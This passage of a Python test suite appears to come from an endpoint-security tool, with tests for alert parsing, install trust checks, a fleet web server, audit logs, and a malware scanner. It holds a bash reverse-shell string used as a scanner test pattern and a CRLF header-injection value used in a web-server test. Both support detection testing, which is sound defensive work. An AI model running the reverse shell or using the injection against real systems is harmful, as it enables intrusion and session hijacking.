        good = json.dumps({"event_type": "alert", "alert": {"signature": "ET TEST", "severity": 1}, "src_ip": "8.8.8.8", "dest_ip": "10.0.0.1"})
        eve.write_bytes(b"x" * 1000 + b"\n" + good.encode() + b"\n")
        with mock.patch.object(suricata, "MAX_CHUNK", 256):
            for _ in range(20):
                s.poll()
        self.assertIn("Suricata: ET TEST", s.alerts.titles())


class ServiceTests(Isolated):
    def test_windows_check_flags_code_that_lives_in_a_user_profile(self):
        # install() uses this location check on Windows (POSIX mode bits mean nothing there), so it must work on every OS
        home = Path.home()
        safe_python = str(Path(home.anchor or "/") / "zz_program_files_like" / "Python312" / "python.exe")
        mine = str(home / "Downloads" / "Defendra" / "main.py")
        with mock.patch.object(service, "MAIN", Path(mine)):
            self.assertEqual(service._user_writable_windows(python=safe_python), [mine])
        elsewhere = Path(home.anchor or "/") / "zz_program_files_like" / "Defendra" / "main.py"
        with mock.patch.object(service, "MAIN", elsewhere):
            self.assertEqual(service._user_writable_windows(python=safe_python), [])

    def test_windows_check_also_flags_a_python_interpreter_in_a_user_profile(self):
        home = Path.home()
        elsewhere = Path(home.anchor or "/") / "zz_program_files_like" / "Defendra" / "main.py"
        user_python = str(home / "AppData" / "Local" / "Programs" / "Python" / "Python312" / "python.exe")
        with mock.patch.object(service, "MAIN", elsewhere):
            self.assertEqual(service._user_writable_windows(python=user_python), [user_python])        # Defendra is safe, its Python is not

    def test_windows_install_is_refused_when_only_the_python_is_in_a_user_profile(self):
        home = Path.home()
        elsewhere = Path(home.anchor or "/") / "zz_program_files_like" / "Defendra" / "main.py"
        user_python = str(home / "AppData" / "Local" / "Programs" / "Python" / "Python312" / "python.exe")
        with mock.patch.object(service, "MAIN", elsewhere), mock.patch.object(service.config, "IS_WINDOWS", True), \
                mock.patch.object(service.sys, "executable", user_python):
            actions, _ = service.install(dry_run=True)
            self.assertTrue(actions[0].startswith("WARNING:"))
            self.assertIn("Python", actions[0])
            with self.assertRaises(RuntimeError):
                service.install()

    @unittest.skipIf(os.name == "nt", "POSIX permission bits; Windows uses _user_writable_windows")
    def test_untrusted_paths_flags_group_and_world_writable_files(self):
        d = self.tmp / "app"
        d.mkdir()
        f = d / "main.py"
        f.write_text("print(1)")
        os.chmod(d, 0o755)
        os.chmod(f, 0o644)
        if config.IS_MAC:
            self.skipTest("macOS uses a different mask")
        self.assertEqual(service.untrusted_paths([d, f], trusted_uids=(os.stat(f).st_uid,)), [])
        os.chmod(f, 0o666)
        self.assertEqual(service.untrusted_paths([d, f], trusted_uids=(os.stat(f).st_uid,)), [str(f)])

    def test_files_owned_by_another_user_are_untrusted(self):
        f = self.tmp / "main.py"
        f.write_text("x")
        self.assertEqual(service.untrusted_paths([f], trusted_uids=(-1,)), [str(f)]) if os.name != "nt" else None

    @unittest.skipIf(os.name == "nt", "POSIX install")
    def test_system_wide_install_from_user_writable_code_is_refused(self):
        with mock.patch.object(config, "is_admin", return_value=True), mock.patch.object(config, "IS_LINUX", True), \
                mock.patch.object(config, "IS_WINDOWS", False), mock.patch.object(config, "IS_MAC", False), \
                mock.patch.object(service, "untrusted_paths", return_value=["/home/bob/defendra/main.py"]), \
                mock.patch("subprocess.run") as run:
            with self.assertRaises(RuntimeError) as cm:
                service.install()
            self.assertIn("privilege-escalation", str(cm.exception))
            run.assert_not_called()
            actions, _ = service.install(dry_run=True)
            self.assertTrue(actions[0].startswith("WARNING:"))

    @unittest.skipIf(os.name == "nt", "POSIX install")
    def test_user_level_install_is_not_blocked(self):
        with mock.patch.object(config, "is_admin", return_value=False), mock.patch.object(config, "IS_LINUX", True), \
                mock.patch.object(config, "IS_WINDOWS", False), mock.patch.object(config, "IS_MAC", False):
            actions, _ = service.install(dry_run=True)
        self.assertFalse(any(a.startswith("WARNING") for a in actions))


# ---------------------------------------------------------------------------------------------------- fleet server
class ServerTests(unittest.TestCase):
    def setUp(self):
        from test_fleet import Server
        self._tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.srv = Server(self._tmp.name)
        self.addCleanup(self._tmp.cleanup)
        self.addCleanup(self.srv.close)

    FORM = {"Content-Type": "application/x-www-form-urlencoded"}

    def test_form_data_cannot_split_the_redirect_header(self):
        cookie = self.srv.login()
        csrf = self.srv.csrf(cookie)
        evil = "x\r\nSet-Cookie: dsess=attacker"
        body = f"csrf={csrf}&cmd=nothing&agent={quote(evil, safe='')}"
        status, _, headers = self.srv.raw("POST", "/commands/cancel", body, {**self.FORM, "Cookie": cookie})
        self.assertEqual(status, 303)
        self.assertNotIn("attacker", headers.get("Set-Cookie", ""))
        self.assertNotIn("\n", headers["Location"])
        self.assertTrue(headers["Location"].startswith("/agent?id=x%0D%0A"))

    def test_token_guessing_on_get_endpoints_is_rate_limited(self):
        from defendra.server.app import RateLimiter
        self.srv.fleet.api_limit = RateLimiter(3)
        codes = [self.srv.raw("GET", "/api/v1/policy", headers={"Authorization": "Bearer nope"})[0] for _ in range(5)]
        self.assertEqual(codes[:3], [401, 401, 401])
        self.assertEqual(codes[3:], [429, 429])
        self.assertEqual(self.srv.raw("GET", "/api/v1/commands", headers={"Authorization": "Bearer nope"})[0], 429)

    def test_changing_a_password_ends_the_other_sessions_of_that_user(self):
        fleet = self.srv.fleet
        stolen, _ = fleet.new_session("admin", "admin")
        mine, _ = fleet.new_session("admin", "admin")
        other, _ = fleet.new_session("someone", "viewer")
        fleet.drop_sessions("admin", keep=mine)
        self.assertIsNone(fleet.session(stolen))
        self.assertIsNotNone(fleet.session(mine))
        self.assertIsNotNone(fleet.session(other))

    def test_password_change_over_http_logs_out_the_stolen_cookie(self):
        from test_fleet import PASSWORD
        stolen = self.srv.login()
        mine = self.srv.login()
        csrf = self.srv.csrf(mine)
        body = f"csrf={csrf}&old={quote(PASSWORD)}&new={quote('a-brand-new-password-1')}"
        self.assertEqual(self.srv.raw("POST", "/account/password", body, {**self.FORM, "Cookie": mine})[0], 303)
        self.assertEqual(self.srv.raw("GET", "/", headers={"Cookie": stolen})[0], 303)       # bounced to /login
        self.assertEqual(self.srv.raw("GET", "/", headers={"Cookie": mine})[0], 200)

    @unittest.skipIf(os.name == "nt", "POSIX permissions")
    def test_fleet_database_is_private(self):
        mode = stat.S_IMODE(os.stat(Path(self._tmp.name) / "f.db").st_mode)
        self.assertEqual(mode, 0o600)


# ---------------------------------------------------------------------------------------------------- audit log
class AuditLogTests(Isolated):
    def test_chain_still_verifies_after_the_audit_changes(self):
        log = audit.AuditLog(self.tmp / "a.log")
        for i in range(5):
            log.append("alert", {"n": i})
        self.assertEqual(audit.verify(self.tmp / "a.log")[:2], (True, 5))

    @unittest.skipIf(os.name == "nt", "POSIX permissions")
    def test_audit_log_is_created_private(self):
        path = self.tmp / "private.log"
        audit.AuditLog(path).append("alert", {"n": 1})
        self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o600)


# ---------------------------------------------------------------------------------------------------- self-protection
class SelfProtectFingerprintTests(Isolated):
    def test_unchanged_files_are_not_rehashed_but_edits_are_seen(self):
        fp, keys = selfprotect._fingerprint()
        real = selfprotect._sha

        def only_sums(p):
            self.assertTrue(str(p).endswith("SHA256SUMS.txt"), f"re-read {p}")
            return real(p)
        with mock.patch.object(selfprotect, "_sha", side_effect=only_sums):
            again, _ = selfprotect._fingerprint((fp, keys))
        self.assertEqual(fp, again)
        victim = next(k for k in fp if k != "../SHA256SUMS.txt" and not k.startswith(".."))
        changed = dict(keys)
        changed[victim] = (0, 0, 0)                          # simulate a stat change on one file
        calls = []
        with mock.patch.object(selfprotect, "_sha", side_effect=lambda p: calls.append(Path(p).name) or real(p)):
            selfprotect._fingerprint((fp, changed))
        self.assertIn(Path(victim).name, calls)
        self.assertLessEqual(len([c for c in calls if c.endswith(".py")]), 1)

    def test_periodic_full_rehash_catches_a_file_with_restored_timestamps(self):
        sp = selfprotect.SelfProtection({}, FakeAlerts(), data_dir=self.tmp)
        name = next(iter(k for k in sp.code if not k.startswith("..")))
        # the file on disk was swapped but kept its size and timestamps: baseline and cache still hold the old hash
        sp.code[name] = sp._observed[name] = "0" * 64
        sp.check_once(now=time.time() + 10)                   # cached: not noticed yet
        self.assertNotIn("Defendra program files changed while running", sp.alerts.titles())
        sp.check_once(now=time.time() + selfprotect.FULL_REHASH_SECONDS + 10)
        self.assertTrue("Defendra program files changed while running" in sp.alerts.titles())


# ---------------------------------------------------------------------------------------------------- SIEM rotation
class SiemRotationTests(Isolated):
    def _exporter(self, path, **kw):
        return siem.SiemExporter({"siem": {"enabled": True, "jsonl_path": str(path), **kw}})

    def test_jsonl_rotates_and_keeps_only_the_configured_copies(self):
        path = self.tmp / "siem.jsonl"
        ex = self._exporter(path, jsonl_max_mb=0.0005, jsonl_backups=2)          # ~500 bytes
        for i in range(40):
            ex.send(Alert("LOW", "TEST", f"alert {i}", "x" * 50))
        names = sorted(p.name for p in self.tmp.iterdir() if p.name.startswith("siem.jsonl"))
        self.assertEqual(names, ["siem.jsonl", "siem.jsonl.1", "siem.jsonl.2"])
        self.assertIsNone(ex.last_error)
        newest = json.loads(path.read_text().splitlines()[-1])
        self.assertEqual(newest["title"], "alert 39")                             # newest line is in the live file

    def test_zero_limit_never_rotates(self):
        path = self.tmp / "siem.jsonl"
        ex = self._exporter(path, jsonl_max_mb=0)
        for i in range(20):
            ex.send(Alert("LOW", "TEST", f"a{i}", "y" * 100))
        self.assertEqual([p.name for p in self.tmp.iterdir() if p.name.startswith("siem.jsonl")], ["siem.jsonl"])

    @unittest.skipIf(os.name == "nt", "POSIX permissions")
    def test_rotated_files_stay_private(self):
        path = self.tmp / "siem.jsonl"
        ex = self._exporter(path, jsonl_max_mb=0.0005, jsonl_backups=1)
        for i in range(20):
            ex.send(Alert("LOW", "TEST", f"a{i}", "z" * 60))
        for p in self.tmp.iterdir():
            if p.name.startswith("siem.jsonl"):
                self.assertEqual(stat.S_IMODE(p.stat().st_mode), 0o600)


# ---------------------------------------------------------------------------------------------------- one IP definition
class InternetHostTests(unittest.TestCase):
    NOT_INTERNET = ["10.0.0.1", "192.168.1.5", "172.16.0.9", "127.0.0.1", "169.254.1.1", "224.0.0.1", "0.0.0.0",
                    "240.0.0.1", "100.64.0.1", "100.127.255.254", "::1", "fe80::1", "fc00::1", "ff02::1", "::", "",
                    "not-an-ip", None]
    INTERNET = ["8.8.8.8", "1.1.1.1", "100.128.0.1", "2001:4860:4860::8888"]

    def test_the_shared_definition(self):
        for ip in self.NOT_INTERNET:
            self.assertFalse(util.is_internet_host(ip), ip)
        for ip in self.INTERNET:
            self.assertTrue(util.is_internet_host(ip), ip)

    def test_every_module_agrees_with_it(self):
        from defendra import ui_model
        for ip in self.NOT_INTERNET + self.INTERNET:
            want = util.is_internet_host(ip)
            self.assertEqual(ui_model.is_public_ip(ip), want, ip)
            self.assertEqual(not _is_private(ip), want if ip is not None else False, ip)

    def test_tailscale_address_is_not_offered_for_lookup_or_blocking(self):
        from defendra import ui_model
        self.assertFalse(ui_model.is_public_ip("100.101.102.103"))
        r = ResponseEngine({"response_mode": "auto"}, FakeAlerts())
        self.assertFalse(r.block_ip("100.101.102.103", "test"))


# ---------------------------------------------------------------------------------------------------- own bytecode
class OwnBytecodeTests(Isolated):
    PAYLOAD = 'PATTERN = "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"\n'          # a string the scanner hunts for

    def setUp(self):
        super().setUp()
        import hashlib
        import py_compile
        self.root = (self.tmp / "install").resolve()
        (self.root / "pkg").mkdir(parents=True)
        self.src = self.root / "pkg" / "mod.py"
        self.src.write_text(self.PAYLOAD)
        self.pyc = Path(py_compile.compile(str(self.src), doraise=True))
        digest = hashlib.sha256(self.src.read_bytes()).hexdigest()
        (self.root / "SHA256SUMS.txt").write_text(f"{digest}  pkg/mod.py\n")
        from tests.test_detectors import CFG
        self.sc = malware_scanner.MalwareScanner(dict(CFG), FakeAlerts())
        self.sc.install_root = self.root
        self.sc.shipped = malware_scanner.load_shipped_hashes(self.root)

    def test_baseline_the_compiled_file_does_contain_the_pattern(self):
        other = self.tmp / "elsewhere.pyc"
        other.write_bytes(self.pyc.read_bytes())
        self.assertTrue(self.sc.scan_file(other))

    def test_compiled_copy_of_a_shipped_unmodified_source_is_trusted(self):
        self.assertEqual(self.sc.scan_file(self.pyc), [])

    def test_a_tampered_pyc_is_still_reported(self):
        data = bytearray(self.pyc.read_bytes())
        i = data.index(b"/dev/tcp/10.0.0.1/4444")
        data[i + 15:i + 19] = b"6666"                         # same length, so the header and size stay valid
        self.pyc.write_bytes(bytes(data))
        self.assertTrue(self.sc.scan_file(self.pyc))

    def test_pyc_of_a_modified_source_is_reported(self):
        self.src.write_text(self.PAYLOAD + "x = 1\n")        # source no longer matches SHA256SUMS.txt
        self.assertTrue(self.sc.scan_file(self.pyc))

    def test_pyc_with_no_source_is_reported(self):
        self.src.unlink()
        self.assertTrue(self.sc.scan_file(self.pyc))

    def test_pyc_for_a_different_source_is_reported(self):
        import py_compile
        other = self.root / "pkg" / "other.py"
        other.write_text(self.PAYLOAD + "y = 2\n")
        evil = Path(py_compile.compile(str(other), doraise=True))
        evil.replace(self.pyc)                                # evil bytecode renamed to look like mod's
        self.assertTrue(self.sc.scan_file(self.pyc))


# ---------------------------------------------------------------------------------------------------- report buckets
class ReportDailyTests(unittest.TestCase):
    @unittest.skipIf(os.name == "nt", "time.tzset is POSIX only")
    def test_daily_bars_always_add_up_to_the_total_in_every_timezone(self):
        from defendra import report
        now = 1_800_000_000.0
        alerts = [Alert("HIGH", "EDR", f"a{i}", "", ts=now - i * 3600 * 5.3) for i in range(0, 34)]      # spread over ~7.5 days
        old = os.environ.get("TZ")
        try:
            for tz in ("UTC", "America/Los_Angeles", "Asia/Kolkata", "Pacific/Kiritimati", "Pacific/Pago_Pago"):
                os.environ["TZ"] = tz
                time.tzset()
                rep = report.build_report(alerts, now=now, days=7, host="h")
                self.assertEqual(len(rep["daily"]), 7, tz)
                self.assertEqual(sum(d["total"] for d in rep["daily"]), rep["total"], tz)
        finally:
            if old is None:
                os.environ.pop("TZ", None)
            else:
                os.environ["TZ"] = old
            time.tzset()


# ---------------------------------------------------------------------------------------------------- popup placement
class PopupPositionTests(unittest.TestCase):
    def test_toast_goes_bottom_right_clear_of_the_taskbar(self):
        from defendra.ui_model import popup_position
        self.assertEqual(popup_position(1920, 1080, 420, 140), (1920 - 420 - 24, 1080 - 140 - 72))

    def test_never_off_screen_even_on_a_tiny_display(self):
        from defendra.ui_model import popup_position
        x, y = popup_position(300, 100, 420, 140)
        self.assertGreaterEqual(x, 0)
        self.assertGreaterEqual(y, 0)


# --------------------------- audit log: cross-process lock ---------------------------

class AuditLockTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.path = os.path.join(self.tmp, "audit.log")

    def test_two_instances_extend_one_chain(self):
        a, b = audit.AuditLog(self.path), audit.AuditLog(self.path)
        for i in range(6):
            (a if i % 2 else b).append("t", {"i": i})
        ok, n, msg = audit.verify(self.path)
        self.assertTrue(ok, msg)
        self.assertEqual(n, 6)

    def test_concurrent_processes_keep_the_chain_valid(self):
        code = ("import sys; sys.path.insert(0, sys.argv[1]); from defendra.audit import AuditLog; "
                "a = AuditLog(sys.argv[2]); [a.append('t', {'i': i}) for i in range(20)]")
        root = os.path.dirname(os.path.dirname(os.path.abspath(audit.__file__)))
        procs = [subprocess.Popen([sys.executable, "-c", code, root, self.path]) for _ in range(4)]
        for p in procs:
            self.assertEqual(p.wait(), 0)
        ok, n, msg = audit.verify(self.path)
        self.assertTrue(ok, msg)
        self.assertEqual(n, 80)

    def test_threads_in_one_process_keep_the_chain_valid(self):
        log = audit.AuditLog(self.path)
        threads = [threading.Thread(target=lambda: [log.append("t", {"n": j}) for j in range(15)]) for _ in range(4)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
        ok, n, msg = audit.verify(self.path)
        self.assertTrue(ok, msg)
        self.assertEqual(n, 60)

    def test_tail_larger_than_one_read_block(self):
        log = audit.AuditLog(self.path)
        log.append("t", {"blob": "x" * 200000})          # one entry far bigger than the 64 KiB read block
        other = audit.AuditLog(self.path)
        other.append("t", {"after": 1})
        log.append("t", {"after": 2})
        ok, n, msg = audit.verify(self.path)
        self.assertTrue(ok, msg)
        self.assertEqual(n, 3)

    def test_half_written_last_line_does_not_glue_entries(self):
        log = audit.AuditLog(self.path)
        log.append("t", {"i": 1})
        with open(self.path, "ab") as f:
            f.write(b'{"seq": 2, "kind": "t", "da')      # crash in the middle of a write
        audit.AuditLog(self.path).append("t", {"i": 2})
        with open(self.path, "rb") as f:
            lines = [ln for ln in f.read().split(b"\n") if ln.strip()]
        self.assertEqual(len(lines), 3)                  # the torn line stays on its own line, the new entry is separate
        self.assertEqual(json.loads(lines[-1])["data"], {"i": 2})

    @unittest.skipIf(os.name == "nt", "POSIX permission bits")
    def test_lock_file_is_private(self):
        audit.AuditLog(self.path).append("t", {})
        self.assertEqual(os.stat(self.path + ".lock").st_mode & 0o777, 0o600)
        self.assertEqual(os.stat(self.path).st_mode & 0o777, 0o600)


# --------------------------- VirusTotal: big files are hashed off the alert path ---------------------------

class VirusTotalDeferredHashTests(unittest.TestCase):
    def setUp(self):
        from defendra import reputation
        self.R = reputation
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.alerts = SimpleNamespace(emitted=[], emit=lambda a: self.alerts.emitted.append(a), subscribe=lambda f: None)
        self.f = self.tmp / "big.bin"
        self.f.write_bytes(b"x" * 2048)
        cfg = {"reputation": {"virustotal": {"enabled": True, "api_key": "K", "min_engines": 1}}}
        self.vt = reputation.VirusTotal(cfg, self.alerts, cache_path=self.tmp / "c.json")
        self.alert = Alert("HIGH", "MALWARE", "Bad", "d", path=str(self.f))

    def test_big_file_is_not_hashed_in_handle(self):
        with mock.patch.object(self.R, "SYNC_HASH_BYTES", 1024), \
                mock.patch.object(self.R, "sha256_of", side_effect=AssertionError("hashed on the alert path")):
            self.vt.handle(self.alert)
        self.assertEqual(self.vt.q.qsize(), 1)
        self.assertEqual(self.vt.q.get_nowait(), (str(self.f), None))

    def test_small_file_is_still_hashed_inline(self):
        self.vt.handle(self.alert)
        path, digest = self.vt.q.get_nowait()
        self.assertEqual(digest, self.R.sha256_of(self.f))

    def test_repeated_alerts_for_a_big_file_queue_once(self):
        with mock.patch.object(self.R, "SYNC_HASH_BYTES", 1024):
            for _ in range(5):
                self.vt.handle(self.alert)
        self.assertEqual(self.vt.q.qsize(), 1)

    def test_worker_finishes_the_hash(self):
        with mock.patch.object(self.R, "SYNC_HASH_BYTES", 1024):
            self.vt.handle(self.alert)
        path, digest = self.vt.q.get_nowait()
        got = self.vt._prepare(path, digest)
        self.assertEqual(got, self.R.sha256_of(self.f))
        self.assertIn(got, self.vt.pending)
        self.assertNotIn(("file", path), self.vt.pending)

    def test_worker_uses_the_cache_for_a_big_file(self):
        digest = self.R.sha256_of(self.f)
        self.vt.cache[digest] = {"ts": time.time(), "result": [9, 70]}
        with mock.patch.object(self.R, "SYNC_HASH_BYTES", 1024):
            self.vt.handle(self.alert)
        path, d = self.vt.q.get_nowait()
        self.assertIsNone(self.vt._prepare(path, d))             # nothing to look up on the network
        self.assertEqual(len(self.alerts.emitted), 1)
        self.assertIn("9 of 70", self.alerts.emitted[0].title)

    def test_big_file_that_vanished_is_skipped(self):
        with mock.patch.object(self.R, "SYNC_HASH_BYTES", 1024):
            self.vt.handle(self.alert)
        path, d = self.vt.q.get_nowait()
        self.f.unlink()
        self.assertIsNone(self.vt._prepare(path, d))
        self.assertFalse(self.vt.pending)


if __name__ == "__main__":
    unittest.main()
